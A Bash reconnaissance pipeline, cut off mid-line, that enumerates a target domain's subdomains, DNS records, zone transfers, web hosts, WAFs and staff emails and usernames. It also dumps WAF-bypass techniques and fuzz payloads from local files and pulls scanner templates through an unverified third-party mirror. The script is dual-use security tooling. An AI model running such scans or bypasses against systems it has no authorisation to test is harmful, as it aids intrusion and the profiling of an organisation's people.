#!/usr/bin/env bash
# kali_recon.sh — ENHANCED recon pipeline: every tool on Kali -> structured output
# usage: ./kali_recon.sh <domain> [--full] [--no-brute] [--stealth] [--threads N]
# requires: subfinder amass dnsx httpx naabu nmap katana ffuf nuclei whatweb wafw00f
# optional: gau arjun dalfox gobuster feroxbuster masscan theHarvester h8mail commix
#           wpscan gitleaks scrapling
# free-only additions (bug bounty zero-budget): massdns dnsgen certspotter hackertarget
#   testssl sslyze sslscan linkfinder cloud_enum s3scanner hakrawler gospider
#   sherlock socialscan gh
# note: passive-first. phase 3+ are ACTIVE — only run against authorised infra.

set -uo pipefail

DOMAIN="${1:-}"
shift || true
FULL=0; BRUTE=1; STEALTH=0; THREADS=40
for a in "$@"; do
  case "$a" in
    --full) FULL=1 ;;
    --no-brute) BRUTE=0 ;;
    --stealth) STEALTH=1 ;;
    --threads) shift; THREADS="${1:-40}" ;;
  esac
done
[ -z "$DOMAIN" ] && { echo "usage: $0 <domain> [--full] [--no-brute] [--stealth] [--threads N]"; exit 1; }
DOMAIN="${DOMAIN#http://}"; DOMAIN="${DOMAIN#https://}"; DOMAIN="${DOMAIN%%/*}"

STAMP="$(date +%Y%m%d_%H%M%S)"
BASE="$(cd "$(dirname "$0")" && pwd)"
OUT="$BASE/_runs/recon_${DOMAIN}_${STAMP}"
mkdir -p "$OUT"/{subs,http,ports,crawl,brute,nuclei,osint,secrets,xss,params,wayback,meta}
LOG="$OUT/meta/pipeline.log"

log() { printf '[%s] %s\n' "$(date +%H:%M:%S)" "$*" | tee -a "$LOG"; }
have() { command -v "$1" >/dev/null 2>&1; }
stage() { log "=== $* ==="; }

# Resolve httpx (Kali ships PD httpx as httpx-toolkit)
resolve_httpx() {
  for c in httpx-toolkit httpx2; do
    if command -v "$c" >/dev/null 2>&1; then echo "$c"; return; fi
  done
  if command -v httpx >/dev/null 2>&1; then
    if ! head -1 "$(command -v httpx)" 2>/dev/null | grep -qi python; then echo httpx; return; fi
  fi
  echo ""
}
HTTPX="$(resolve_httpx)"
[ -n "$HTTPX" ] && log "httpx resolved -> $HTTPX" || log "WARN httpx (PD) not found"

# Resolve amass (Kali wraps in sudo libpostal_data)
resolve_amass() {
  [ -x /usr/lib/amass/amass ] && { echo /usr/lib/amass/amass; return; }
  command -v amass >/dev/null 2>&1 && echo amass || echo ""
}
AMASS="$(resolve_amass)"
[ -n "$AMASS" ] && log "amass resolved -> $AMASS" || log "WARN amass not found"

# Nuclei template manager
NT_MIRROR="${NT_MIRROR:-https://ghfast.top/https://github.com}"
NT_TAG="${NT_TAG:-v10.4.9}"
TPL_DIR="${NUCLEI_TEMPLATES_DIR:-$HOME/.local/nuclei-templates}"
install_nuclei_templates() {
  if [ -n "$(find "$TPL_DIR" -name '*.yaml' -print -quit 2>/dev/null)" ]; then
    log "nuclei-templates present ($(find "$TPL_DIR" -name '*.yaml' | wc -l) yaml)"; return 0
  fi
  log "nuclei-templates empty -> pulling via mirror $NT_MIRROR"
  local tmp; tmp="$(mktemp -d)"
  if curl -sL --max-time 900 -o "$tmp/nt.zip" \
      "$NT_MIRROR/projectdiscovery/nuclei-templates/archive/refs/tags/${NT_TAG}.zip" \
      && unzip -q -o "$tmp/nt.zip" -d "$tmp/x"; then
    mkdir -p "$TPL_DIR"
    local src; src="$(ls -d "$tmp"/x/*/ | head -1)"
    cp -r "$src". "$TPL_DIR"/
    log "templates installed: $(find "$TPL_DIR" -name '*.yaml' | wc -l) yaml"
  else
    log "WARN template install failed (mirror unreachable?)"
  fi
  rm -rf "$tmp"
}

SECLISTS=/usr/share/seclists
DIRLIST="$SECLISTS/Discovery/Web-Content/raft-medium-directories.txt"
[ -f "$DIRLIST" ] || DIRLIST="$SECLISTS/Discovery/Web-Content/common.txt"
RESOLVERS="$SECLISTS/Miscellaneous/dns-resolvers.txt"

log "target=$DOMAIN  out=$OUT  full=$FULL brute=$BRUTE stealth=$STEALTH threads=$THREADS"

# =========================================================================
# PHASE 1: Passive Subdomain Enumeration
# =========================================================================
stage "P1 passive subdomain enum"
: > "$OUT/subs/all.txt"

if have subfinder; then
  subfinder -d "$DOMAIN" -silent -all -o "$OUT/subs/subfinder.txt" >>"$LOG" 2>&1 \
    && log "subfinder: $(wc -l <"$OUT/subs/subfinder.txt") subs"
  cat "$OUT/subs/subfinder.txt" >> "$OUT/subs/all.txt" 2>/dev/null
else log "skip subfinder (missing)"; fi

if [ -n "$AMASS" ] && [ "$FULL" = 1 ]; then
  timeout 300 "$AMASS" enum -passive -silent -d "$DOMAIN" > "$OUT/subs/amass.txt" 2>>"$LOG" || true
  grep -oE '([a-zA-Z0-9_-]+\.)+[a-zA-Z]{2,}' "$OUT/subs/amass.txt" 2>/dev/null | sort -u > "$OUT/subs/amass.clean" || true
  log "amass: $(wc -l <"$OUT/subs/amass.clean" 2>/dev/null || echo 0) subs"
  cat "$OUT/subs/amass.clean" >> "$OUT/subs/all.txt" 2>/dev/null
fi

# LTX2 crt.sh scout
CRT="$BASE/tools/recon/crtsh-scout.py"
if [ -f "$CRT" ]; then
  python3 "$CRT" "$DOMAIN" >> "$OUT/subs/crtsh.txt" 2>>"$LOG" && log "crtsh-scout done"
  grep -oE '[a-zA-Z0-9._-]+\.'"${DOMAIN//./\\.}" "$OUT/subs/crtsh.txt" 2>/dev/null >> "$OUT/subs/all.txt"
fi

# certspotter — free CT alternative (no API key)
if have curl; then
  curl -s -m 30 "https://api.certspotter.com/v1/issuances?domain=${DOMAIN}&include_subdomains=true&expand=dns_names" \
    2>/dev/null | grep -oE '[a-zA-Z0-9._-]+\.'"${DOMAIN//./\\.}" | sort -u > "$OUT/subs/certspotter.txt" 2>>"$LOG" || true
  [ -s "$OUT/subs/certspotter.txt" ] && log "certspotter: $(wc -l <"$OUT/subs/certspotter.txt") subs" || log "certspotter: 0"
  cat "$OUT/subs/certspotter.txt" >> "$OUT/subs/all.txt" 2>/dev/null
fi

# --- P1 extra sources: exhaust ALL free passive sources (no API key) ---

# jldc.me — aggregated CT sources (free)
if have curl; then
  curl -sL -m 20 "https://jldc.me/anubis/subdomains/${DOMAIN}" 2>/dev/null \
    | grep -oE '[a-zA-Z0-9._-]+\.'"${DOMAIN//./\\.}" | sort -u > "$OUT/subs/jldc.txt" 2>>"$LOG" || true
  log "jldc/anubis: $(wc -l <"$OUT/subs/jldc.txt" 2>/dev/null || echo 0) subs"
  cat "$OUT/subs/jldc.txt" >> "$OUT/subs/all.txt" 2>/dev/null
fi

# OTX AlienVault — passive DNS + CT (free, no key)
if have curl; then
  curl -s -m 20 "https://otx.alienvault.com/api/v1/indicators/domain/${DOMAIN}/passive_dns" 2>/dev/null \
    | grep -oE '"hostname": *"[a-zA-Z0-9._-]+"' | grep -oE '[a-zA-Z0-9._-]+' | sort -u > "$OUT/subs/otx.txt" 2>>"$LOG" || true
  log "otx: $(wc -l <"$OUT/subs/otx.txt" 2>/dev/null || echo 0) subs"
  cat "$OUT/subs/otx.txt" >> "$OUT/subs/all.txt" 2>/dev/null
fi

# urlscan.io — search API (free, no key for search)
if have curl; then
  curl -s -m 20 "https://urlscan.io/api/v1/search/?q=domain:${DOMAIN}&size=1000" 2>/dev/null \
    | grep -oE '"(page|domain)": *"[a-zA-Z0-9._-]+"' | grep -oE '[a-zA-Z0-9._-]+\.'"${DOMAIN//./\\.}" | sort -u > "$OUT/subs/urlscan.txt" 2>>"$LOG" || true
  log "urlscan: $(wc -l <"$OUT/subs/urlscan.txt" 2>/dev/null || echo 0) subs"
  cat "$OUT/subs/urlscan.txt" >> "$OUT/subs/all.txt" 2>/dev/null
fi

# rapiddns.io — live subdomain DB (free, no key)
if have curl; then
  curl -s -m 20 "https://rapiddns.io/subdomain/${DOMAIN}?full=1" 2>/dev/null \
    | grep -oE '[a-zA-Z0-9._-]+\.'"${DOMAIN//./\\.}" | sort -u > "$OUT/subs/rapiddns.txt" 2>>"$LOG" || true
  log "rapiddns: $(wc -l <"$OUT/subs/rapiddns.txt" 2>/dev/null || echo 0) subs"
  cat "$OUT/subs/rapiddns.txt" >> "$OUT/subs/all.txt" 2>/dev/null
fi

# hackertarget host search (free API, rate limited)
if have curl; then
  curl -s -m 15 "https://api.hackertarget.com/hostsearch/?q=${DOMAIN}" 2>/dev/null \
    | grep -oE '^[a-zA-Z0-9._-]+' | sort -u > "$OUT/subs/hackertarget.txt" 2>>"$LOG" || true
  log "hackertarget hosts: $(wc -l <"$OUT/subs/hackertarget.txt" 2>/dev/null || echo 0) subs"
  cat "$OUT/subs/hackertarget.txt" >> "$OUT/subs/all.txt" 2>/dev/null
fi

# web archive (web.archive.org CDX) — subdomain dari historical crawl (free)
if have curl; then
  curl -s -m 30 "http://web.archive.org/cdx/search/cdx?url=*.${DOMAIN}/*&output=json&fl=original&collapse=urlkey&limit=5000" 2>/dev/null \
    | grep -oE '[a-zA-Z0-9._-]+\.'"${DOMAIN//./\\.}" | sort -u > "$OUT/subs/webarchive.txt" 2>>"$LOG" || true
  log "webarchive cdx: $(wc -l <"$OUT/subs/webarchive.txt" 2>/dev/null || echo 0) subs"
  cat "$OUT/subs/webarchive.txt" >> "$OUT/subs/all.txt" 2>/dev/null
fi

# digitorus (certstream aggregated — free)
if have curl; then
  curl -s -m 20 "https://digitorus.com/search?q=${DOMAIN}&output=json" 2>/dev/null \
    | grep -oE '"[a-zA-Z0-9._-]+\.'"${DOMAIN//./\\.}"'"' | tr -d '"' | sort -u > "$OUT/subs/digitorus.txt" 2>>"$LOG" || true
  log "digitorus: $(wc -l <"$OUT/subs/digitorus.txt" 2>/dev/null || echo 0) subs"
  cat "$OUT/subs/digitorus.txt" >> "$OUT/subs/all.txt" 2>/dev/null
fi

# threatminer (free, no key)
if have curl; then
  curl -s -m 15 "https://api.threatminer.org/v2/domain.php?q=${DOMAIN}&rt=1" 2>/dev/null \
    | grep -oE '"[a-zA-Z0-9._-]+\.'"${DOMAIN//./\\.}"'"' | tr -d '"' | sort -u > "$OUT/subs/threatminer.txt" 2>>"$LOG" || true
  log "threatminer: $(wc -l <"$OUT/subs/threatminer.txt" 2>/dev/null || echo 0) subs"
  cat "$OUT/subs/threatminer.txt" >> "$OUT/subs/all.txt" 2>/dev/null
fi

# wayback subdomain extraction — parse hostname dari gau/wayback output (P1.5 hasil dibawa balik)
# (dijalankan ulang di P1.5 setelah gau selesai — lihat P1.5 wayback-subs block)

# massdns — active subdomain brute force (FREE, no key)
SUBWORDLIST="${SUBWORDLIST:-$SECLISTS/Discovery/DNS/subdomains-top1million-20000.txt}"
if have massdns && [ "$BRUTE" = 1 ] && [ -f "$SUBWORDLIST" ] && [ -f "$RESOLVERS" ]; then
  sed "s/\$/.${DOMAIN}/" "$SUBWORDLIST" > "$OUT/subs/massdns_input.txt" 2>/dev/null
  massdns -r "$RESOLVERS" -t A -o S -w "$OUT/subs/massdns_raw.txt" "$OUT/subs/massdns_input.txt" >>"$LOG" 2>&1 || true
  grep -oE '[a-zA-Z0-9._-]+\.'"${DOMAIN//./\\.}" "$OUT/subs/massdns_raw.txt" 2>/dev/null | sort -u > "$OUT/subs/massdns.txt"
  log "massdns brute: $(wc -l <"$OUT/subs/massdns.txt" 2>/dev/null || echo 0) subs"
  cat "$OUT/subs/massdns.txt" >> "$OUT/subs/all.txt" 2>/dev/null
elif [ "$BRUTE" = 0 ]; then
  log "skip massdns (disabled — pass without --no-brute to enable)"
elif ! have massdns; then
  log "skip massdns (binary missing)"
else
  log "skip massdns (wordlist or resolvers missing: $SUBWORDLIST / $RESOLVERS)"
fi

# DNS record enumeration — A/AAAA/NS/MX/TXT/SOA/CNAME/CAA (free, dig-based)
if have dig; then
  for rec in A AAAA NS MX TXT SOA CNAME CAA; do
    echo "=== $rec ===" >> "$OUT/subs/dns_records.txt"
    dig +noall +answer "$DOMAIN" "$rec" 2>/dev/null | grep -v '^;' >> "$OUT/subs/dns_records.txt"
  done
  dig +short "$DOMAIN" NS 2>/dev/null | sort -u > "$OUT/subs/ns_servers.txt"
  log "DNS records: $(grep -cv '^=\|^$' "$OUT/subs/dns_records.txt" 2>/dev/null || echo 0) entries, $(wc -l <"$OUT/subs/ns_servers.txt" 2>/dev/null || echo 0) NS servers"
else log "skip DNS records (no dig)"; fi

# AXFR zone transfer attempt against each NS (free — dnsrecon + dig fallback)
if [ -s "$OUT/subs/ns_servers.txt" ]; then
  : > "$OUT/subs/axfr_results.txt" 2>/dev/null
  while read -r ns; do
    [ -z "$ns" ] && continue
    dig +short AXFR "$DOMAIN" "@$ns" >> "$OUT/subs/axfr_results.txt" 2>/dev/null
    if have dnsrecon; then
      dnsrecon -d "$DOMAIN" -n "$ns" -t axfr >> "$OUT/subs/axfr_results.txt" 2>>"$LOG" || true
    fi
  done < "$OUT/subs/ns_servers.txt"
  AXFR_HITS=$(grep -c "IN" "$OUT/subs/axfr_results.txt" 2>/dev/null || echo 0)
  if [ "$AXFR_HITS" -gt 0 ]; then
    log "AXFR: ${AXFR_HITS} records leaked (CRITICAL) — extracting subdomains"
    grep -oE '[a-zA-Z0-9._-]+\.'"${DOMAIN//./\\.}"' "$OUT/subs/axfr_results.txt" | sort -u > "$OUT/subs/axfr_subs.txt"
    cat "$OUT/subs/axfr_subs.txt" >> "$OUT/subs/all.txt" 2>/dev/null
  else log "AXFR: 0 (zone transfer refused — boundary SOLID)"; fi
else log "skip AXFR (no NS servers found)"; fi

# NSEC zone walking via dnsrecon (free — DNSSEC misconfiguration)
if have dnsrecon && [ -s "$OUT/subs/ns_servers.txt" ]; then
  FIRST_NS=$(head -1 "$OUT/subs/ns_servers.txt")
  timeout 60 dnsrecon -d "$DOMAIN" -n "$FIRST_NS" -t zonewalk > "$OUT/subs/nsec_walk.txt" 2>>"$LOG" || true
  NSEC_HITS=$(grep -c "IN" "$OUT/subs/nsec_walk.txt" 2>/dev/null || echo 0)
  if [ "$NSEC_HITS" -gt 0 ]; then
    log "NSEC walk: ${NSEC_HITS} records (DNSSEC enumerable) — extracting subdomains"
    grep -oE '[a-zA-Z0-9._-]+\.'"${DOMAIN//./\\.}"' "$OUT/subs/nsec_walk.txt" | sort -u > "$OUT/subs/nsec_subs.txt"
    cat "$OUT/subs/nsec_subs.txt" >> "$OUT/subs/all.txt" 2>/dev/null
  else log "NSEC walk: 0 (no DNSSEC or not enumerable)"; fi
else log "skip NSEC walk (missing dnsrecon or NS)"; fi

# merge + root
echo "$DOMAIN" >> "$OUT/subs/all.txt"
sort -u "$OUT/subs/all.txt" | grep -E '^[a-zA-Z0-9._-]+$' > "$OUT/subs/unique.txt"
log "P1 total unique: $(wc -l <"$OUT/subs/unique.txt")"

# =========================================================================
# PHASE 1.5: Historical URL Discovery (gau)
# =========================================================================
stage "P1.5 historical URL discovery"
if have gau; then
  gau --o "$OUT/wayback/gau.txt" "$DOMAIN" >>"$LOG" 2>&1 || true
  wayback_count=0
  [ -f "$OUT/wayback/gau.txt" ] && wayback_count=$(wc -l <"$OUT/wayback/gau.txt")
  log "gau wayback urls: $wayback_count"
else log "skip gau (missing)"; fi

# wayback-harvest fallback — gau missing atau 0 URL → CDX harvest langsung (custom, anonymous)
if [ ! -s "$OUT/wayback/gau.txt" ] && [ -f "$BASE/tools/recon/wayback-harvest.py" ] && [ -n "$DOMAIN" ]; then
  timeout 120 python3 "$BASE/tools/recon/wayback-harvest.py" "$DOMAIN" > "$OUT/wayback/gau.txt" 2>>"$LOG" || true
  log "wayback-harvest fallback: $(wc -l <"$OUT/wayback/gau.txt" 2>/dev/null || echo 0) URLs (gau unavailable/empty)"
fi

# wayback-subs: extract subdomains from historical URLs → merge into subs (exhaustion)
if [ -s "$OUT/wayback/gau.txt" ]; then
  grep -oE 'https?://[a-zA-Z0-9._-]+\.'"${DOMAIN//./\\.}" "$OUT/wayback/gau.txt" 2>/dev/null \
    | sed 's|https\?://||' | sort -u > "$OUT/subs/wayback_subs.txt" || true
  wayback_new=0
  if [ -s "$OUT/subs/wayback_subs.txt" ]; then
    # count only NEW subdomains not already in unique.txt
    wayback_new=$(comm -23 "$OUT/subs/wayback_subs.txt" "$OUT/subs/unique.txt" 2>/dev/null | wc -l)
    cat "$OUT/subs/wayback_subs.txt" >> "$OUT/subs/all.txt" 2>/dev/null
    # re-merge unique
    sort -u "$OUT/subs/all.txt" | grep -E '^[a-zA-Z0-9._-]+$' > "$OUT/subs/unique.txt"
  fi
  log "wayback-subs: +$wayback_new new subs (total now $(wc -l <"$OUT/subs/unique.txt"))"
fi

# =========================================================================
# PHASE 1.5b: Subdomain Permutation (dnsgen — FREE)
# =========================================================================
stage "P1.5b subdomain permutation (dnsgen)"
if have dnsgen && [ -s "$OUT/subs/unique.txt" ]; then
  cat "$OUT/subs/unique.txt" | dnsgen - 2>/dev/null | sort -u > "$OUT/subs/permutations.txt" || true
  perm_count=$(wc -l <"$OUT/subs/permutations.txt" 2>/dev/null || echo 0)
  log "dnsgen permutations: $perm_count"
  # resolve permutations with dnsx
  if have dnsx && [ -s "$OUT/subs/permutations.txt" ]; then
    dnsx -l "$OUT/subs/permutations.txt" -silent -a -resp-only 2>/dev/null | sort -u > "$OUT/subs/perm_resolved.txt" || true
    log "permutations resolved: $(wc -l <"$OUT/subs/perm_resolved.txt" 2>/dev/null || echo 0)"
    cut -d',' -f1 "$OUT/subs/perm_resolved.txt" 2>/dev/null | sort -u >> "$OUT/subs/all.txt"
  fi
else log "skip dnsgen (missing or no subs)"; fi

# =========================================================================
# PHASE 1.7: Reverse IP + ASN (hackertarget — FREE, no key)
# =========================================================================
stage "P1.7 reverse IP + ASN"
IPS=""
if have curl; then
  : > "$OUT/meta/reverse_ip.txt" 2>/dev/null
  # get IPs from resolved subdomains (resolve here since P2 hasn't run yet)
  if have dnsx && [ -s "$OUT/subs/unique.txt" ]; then
    dnsx -l "$OUT/subs/unique.txt" -silent -a -resp-only 2>/dev/null | sort -u > "$OUT/meta/all_ips.txt" || true
  fi
  [ -f "$OUT/ports/ips.txt" ] && cat "$OUT/ports/ips.txt" >> "$OUT/meta/all_ips.txt" 2>/dev/null
  sort -u "$OUT/meta/all_ips.txt" 2>/dev/null > "$OUT/meta/ips_unique.txt" || true
  while read -r ip; do
    [ -z "$ip" ] && continue
    curl -s -m 10 "https://api.hackertarget.com/reverseiplookup/?q=${ip}" 2>/dev/null >> "$OUT/meta/reverse_ip.txt" || true
    echo "" >> "$OUT/meta/reverse_ip.txt"
  done < "$OUT/meta/ips_unique.txt" 2>/dev/null
  # ASN lookup
  curl -s -m 10 "https://api.hackertarget.com/aslookup/?q=${DOMAIN}" 2>/dev/null > "$OUT/meta/asn.txt" || true
  # RIPEstat (free, anonymous — ASN + netblock + announcing prefix)
  if have curl; then
    FIRST_IP=$(head -1 "$OUT/meta/ips_unique.txt" 2>/dev/null)
    if [ -n "$FIRST_IP" ]; then
      curl -s -m 10 "https://stat.ripe.net/data/whois/data.json?resource=${FIRST_IP}" 2>/dev/null \
        | jq -r '.data.records[]?[]?.value // empty' 2>/dev/null | sort -u > "$OUT/meta/ripestat.txt" || true
      log "RIPEstat: $(wc -l <"$OUT/meta/ripestat.txt" 2>/dev/null || echo 0) whois entries (free, no key)"
      # RADB whois — route/origin info (free, anonymous, only if ASN resolved)
      RIPE_ASN=$(curl -s -m 8 "https://stat.ripe.net/data/network-info/data.json?resource=${FIRST_IP}" 2>/dev/null | jq -r '.data.asn // empty' 2>/dev/null)
      if [ -n "$RIPE_ASN" ] && have whois; then
        whois -h whois.radb.net -- "-i origin AS${RIPE_ASN}" 2>/dev/null \
          | grep -i "route\|origin\|descr" > "$OUT/meta/radb_routes.txt" || true
        log "RADB routes (AS${RIPE_ASN}): $(wc -l <"$OUT/meta/radb_routes.txt" 2>/dev/null || echo 0) entries"
      else log "skip RADB (no ASN resolved)"; fi
    fi
  fi
  log "reverse IP: $(grep -cv '^$' "$OUT/meta/reverse_ip.txt" 2>/dev/null || echo 0) results"
  log "ASN: $(cat "$OUT/meta/asn.txt" 2>/dev/null | head -1 || echo 'none')"
else log "skip reverse IP/ASN (no resolved IPs yet — will retry in P3)"; fi

# =========================================================================
# PHASE 2: Resolve + HTTP Probe + Tech Fingerprint
# =========================================================================
stage "P2 resolve + http probe"
: > "$OUT/http/alive.txt"

if have dnsx; then
  dnsx -l "$OUT/subs/unique.txt" -silent -a -resp -o "$OUT/http/dnsx.txt" >>"$LOG" 2>&1 || true
  awk '{print $1}' "$OUT/http/dnsx.txt" 2>/dev/null | sort -u > "$OUT/http/resolved.txt"
  resolved_count=$(wc -l <"$OUT/http/resolved.txt" 2>/dev/null || echo 0)
  log "dnsx resolved: $resolved_count"
  # FALLBACK: if dnsx fails (some domains don't resolve via dnsx), use dig
  if [ "$resolved_count" -eq 0 ] && have dig; then
    log "dnsx returned 0 — falling back to dig"
    while read -r h; do
      [ -z "$h" ] && continue
      ip=$(dig +short "$h" A 2>/dev/null | head -1)
      [ -n "$ip" ] && echo "$h" >> "$OUT/http/resolved.txt"
    done < "$OUT/subs/unique.txt"
    sort -u "$OUT/http/resolved.txt" -o "$OUT/http/resolved.txt"
    log "dig fallback resolved: $(wc -l <"$OUT/http/resolved.txt" 2>/dev/null || echo 0)"
  fi
else
  cp "$OUT/subs/unique.txt" "$OUT/http/resolved.txt"
  log "no dnsx — using unique.txt directly"
fi

if [ -n "$HTTPX" ]; then
  "$HTTPX" -l "$OUT/http/resolved.txt" -silent -threads "$THREADS" \
    -status-code -title -tech-detect -cdn -follow-redirects \
    -o "$OUT/http/httpx.txt" >>"$LOG" 2>&1 || true
  awk '{print $1}' "$OUT/http/httpx.txt" 2>/dev/null | sort -u > "$OUT/http/alive.txt"
  log "httpx alive: $(wc -l <"$OUT/http/alive.txt" 2>/dev/null || echo 0)"
else log "skip httpx (PD binary missing)"; fi

# whatweb tech fingerprint
if have whatweb; then
  while read -r u; do
    whatweb -q --no-errors --log-brief="$OUT/http/whatweb.txt" "$u" >>"$LOG" 2>&1 || true
  done < "$OUT/http/alive.txt"
  log "whatweb done"
fi

# tech-intel — correlate whatweb fingerprint with blitzstrike tech DB (89 techs -> vulns/paths/tools)
if [ -s "$OUT/http/whatweb.txt" ] && [ -f "$BASE/tools/recon/tech-intel.py" ]; then
  python3 "$BASE/tools/recon/tech-intel.py" "$OUT/http/whatweb.txt" "$OUT/http/tech_probe_paths.txt" \
    > "$OUT/http/tech_intel.txt" 2>>"$LOG" || true
  log "tech-intel: $(head -1 "$OUT/http/tech_intel.txt" 2>/dev/null || echo 'no output')"
  # probe tech-specific paths against alive hosts (200 = candidate surface)
  if [ -s "$OUT/http/tech_probe_paths.txt" ]; then
    : > "$OUT/http/tech_paths.txt" 2>/dev/null
    while read -r alive; do
      while read -r tp; do
        [ -z "$tp" ] && continue
        tcode=$(curl -s -o /dev/null -w '%{http_code}' -m 8 "${alive}${tp}" 2>/dev/null)
        [ "$tcode" = "200" ] && echo "[${tcode}] ${alive}${tp}" >> "$OUT/http/tech_paths.txt"
      done < "$OUT/http/tech_probe_paths.txt"
    done < "$OUT/http/alive.txt"
    log "tech-intel path probe: $(wc -l <"$OUT/http/tech_paths.txt" 2>/dev/null || echo 0) hits (200)"
  fi
else log "skip tech-intel (no whatweb output or script missing)"; fi

# favicon hash fingerprint (mmh3 — anonymous favicon fingerprinting)
if have curl && [ -s "$OUT/http/alive.txt" ]; then
  python3 - << 'PYEOF' >> "$OUT/http/favicon_hash.txt" 2>>"$LOG"
import urllib.request, ssl, base64, sys
try:
    import mmh3
    ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = False
    for line in sys.stdin:
        u = line.strip()
        if not u: continue
        try:
            req = urllib.request.Request(u.rstrip("/") + "/favicon.ico", headers={"User-Agent": "Mozilla/5.0"})
            data = urllib.request.urlopen(req, context=ctx, timeout=8).read()
            enc = base64.encodebytes(data)
            print(f"{u} http.favicon.hash:{mmh3.hash(enc)}")
        except Exception: pass
except ImportError:
    print("[!] pip3 install --user --break-system-packages mmh3  # favicon hash disabled", file=sys.stderr)
PYEOF
  [ -s "$OUT/http/favicon_hash.txt" ] && log "favicon hashes: $(wc -l < "$OUT/http/favicon_hash.txt") (favicon fingerprint for cross-target matching)" || log "favicon hash: 0 (no favicon or mmh3 missing)"
else log "skip favicon hash"; fi

# wafw00f WAF detection
if have wafw00f; then
  while read -r u; do
    wafw00f -a "$u" -o "$OUT/http/waf_$(echo "$u" | tr -c 'a-zA-Z0-9' '_').json" -f json >>"$LOG" 2>&1 || true
  done < "$OUT/http/alive.txt"
  log "wafw00f done"
fi

# waf-detect — blitzstrike signature DB fallback (header+body, confidence additive)
# catches WAFs wafw00f misses (e.g. custom CDN rules); complements Bluegrave cookie doctrine
if [ -s "$OUT/http/alive.txt" ] && [ -f "$BASE/tools/recon/waf-detect.py" ]; then
  mapfile -t WALIVE < <(head -10 "$OUT/http/alive.txt")
  python3 "$BASE/tools/recon/waf-detect.py" "${WALIVE[@]}" > "$OUT/http/waf_detect.txt" 2>>"$LOG" || true
  waf_hits=$(grep -c "WAF:" "$OUT/http/waf_detect.txt" 2>/dev/null || echo 0)
  log "waf-detect (blitzstrike sigs): ${waf_hits} WAF detected / ${#WALIVE[@]} hosts probed"
  # bypass_techniques — when WAF detected, dump matching bypass doctrine for the operator
  if [ "$waf_hits" -gt 0 ] && [ -f "$BASE/tools/intel/bypass_techniques.json" ] && have jq; then
    jq -r '.categories[] | select(.id=="waf") | "DEFENSE: \(.defense)",
      (.techniques[] | "  [\(.name)] \(.how)  EXAMPLE: \(.example)")' \
      "$BASE/tools/intel/bypass_techniques.json" > "$OUT/http/waf_bypass.txt" 2>>"$LOG" || true
    log "WAF bypass doctrine dumped: $(grep -c '^\[' "$OUT/http/waf_bypass.txt" 2>/dev/null || echo 0) techniques -> http/waf_bypass.txt"
  fi
else log "skip waf-detect (no alive or script missing)"; fi

# =========================================================================
# PHASE 2.5: Parameter Discovery (arjun) + OSINT (theHarvester, h8mail)
# =========================================================================
stage "P2.5 parameter discovery + OSINT"

# arjun - parameter discovery on alive hosts
if have arjun && [ -s "$OUT/http/alive.txt" ]; then
  arjun -i "$OUT/http/alive.txt" -t "$THREADS" -oJ "$OUT/params/arjun.json" >>"$LOG" 2>&1 || true
  log "arjun parameter discovery done"
else log "skip arjun (missing or no alive hosts)"; fi

# fuzz_points wordlist — blitzstrike FUZZ_POINTS param-name candidates (ffuf/param brute + manual)
if [ -f "$BASE/tools/intel/fuzzer_data.json" ] && have jq; then
  jq -r '.FUZZ_POINTS[]' "$BASE/tools/intel/fuzzer_data.json" > "$OUT/params/fuzz_points.txt" 2>/dev/null || true
  jq -r '.PRIORITY_PARAM_HINTS[]?' "$BASE/tools/intel/fuzzer_data.json" > "$OUT/params/priority_params.txt" 2>/dev/null || true
  # sub-keys materialized for operator + custom probes: payloads, error patterns, chains, tech augments
  jq -r '.FUZZ_PAYLOADS | to_entries[] | .key as $k | .value[] | "\($k)\t\(.)"' \
    "$BASE/tools/intel/fuzzer_data.json" > "$OUT/params/fuzz_payloads.txt" 2>/dev/null || true
  jq -r '.VULNERABLE_PATTERNS | to_entries[] | .key as $k | .value[] | "\($k)\t\(.)"' \
    "$BASE/tools/intel/fuzzer_data.json" > "$OUT/params/vulnerable_patterns.txt" 2>/dev/null || true
  jq '.CHAIN_RULES, .CHAIN_PAYLOADS' "$BASE/tools/intel/fuzzer_data.json" > "$OUT/params/chain_rules.json" 2>/dev/null || true
  jq '.TECH_PAYLOAD_AUGMENTS' "$BASE/tools/intel/fuzzer_data.json" > "$OUT/params/tech_augments.json" 2>/dev/null || true
  log "fuzz wordlists: $(wc -l <"$OUT/params/fuzz_points.txt" 2>/dev/null || echo 0) param names + $(wc -l <"$OUT/params/priority_params.txt" 2>/dev/null || echo 0) priority + $(wc -l <"$OUT/params/fuzz_payloads.txt" 2>/dev/null || echo 0) payloads + $(wc -l <"$OUT/params/vulnerable_patterns.txt" 2>/dev/null || echo 0) error patterns (blitzstrike)"
fi

# theHarvester - email / subdomain OSINT
if have theHarvester; then
  theHarvester -d "$DOMAIN" -b all -f "$OUT/osint/theHarvester.html" >>"$LOG" 2>&1 || true
  log "theHarvester OSINT done"
else log "skip theHarvester (missing)"; fi

# h8mail - breach correlation (requires target email patterns)
if have h8mail && [ -s "$OUT/osint/theHarvester.html" 2>/dev/null ]; then
  grep -oE '[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.'"${DOMAIN//./\\.}" "$OUT/osint/theHarvester.html" \
    > "$OUT/osint/emails.txt" 2>/dev/null || true
  [ -s "$OUT/osint/emails.txt" ] && log "emails extracted: $(wc -l <"$OUT/osint/emails.txt")" || true
fi

# sherlock — username enumeration across platforms (FREE)
if have sherlock; then
  timeout 120 sherlock "${DOMAIN%%.*}" --timeout 5 --print-found 2>/dev/null > "$OUT/osint/sherlock.txt" || true
  log "sherlock: $(grep -c 'FOUND' "$OUT/osint/sherlock.txt" 2>/dev/null || echo 0) platforms"
else log "skip sherlock (missing)"; fi

# socialscan — username/email check (FREE)
if have socialscan; then
  timeout 60 socialscan "${DOMAIN%%.*}" 2>/dev/null > "$OUT/osint/socialscan.txt" || true
  log "socialscan: $(wc -l <"$OUT/osint/socialscan.txt" 2>/dev/null || echo 0) results"
else log "skip socialscan (missing)"; fi

# =========================================================================
# PHASE 2.7: SSL/TLS Analysis (testssl + sslyze + sslscan — ALL FREE, NEW)
# =========================================================================
stage "P2.7 SSL/TLS analysis"
TLS_TARGETS="$OUT/http/alive.txt"
if have testssl && [ -s "$TLS_TARGETS" ]; then
  while read -r u; do
    [[ "$u" != https://* ]] && continue
    tag=$(echo "$u" | tr -c 'a-zA-Z0-9' '_')
    timeout 120 testssl --quiet --color 0 --severity HIGH --warnings batch \
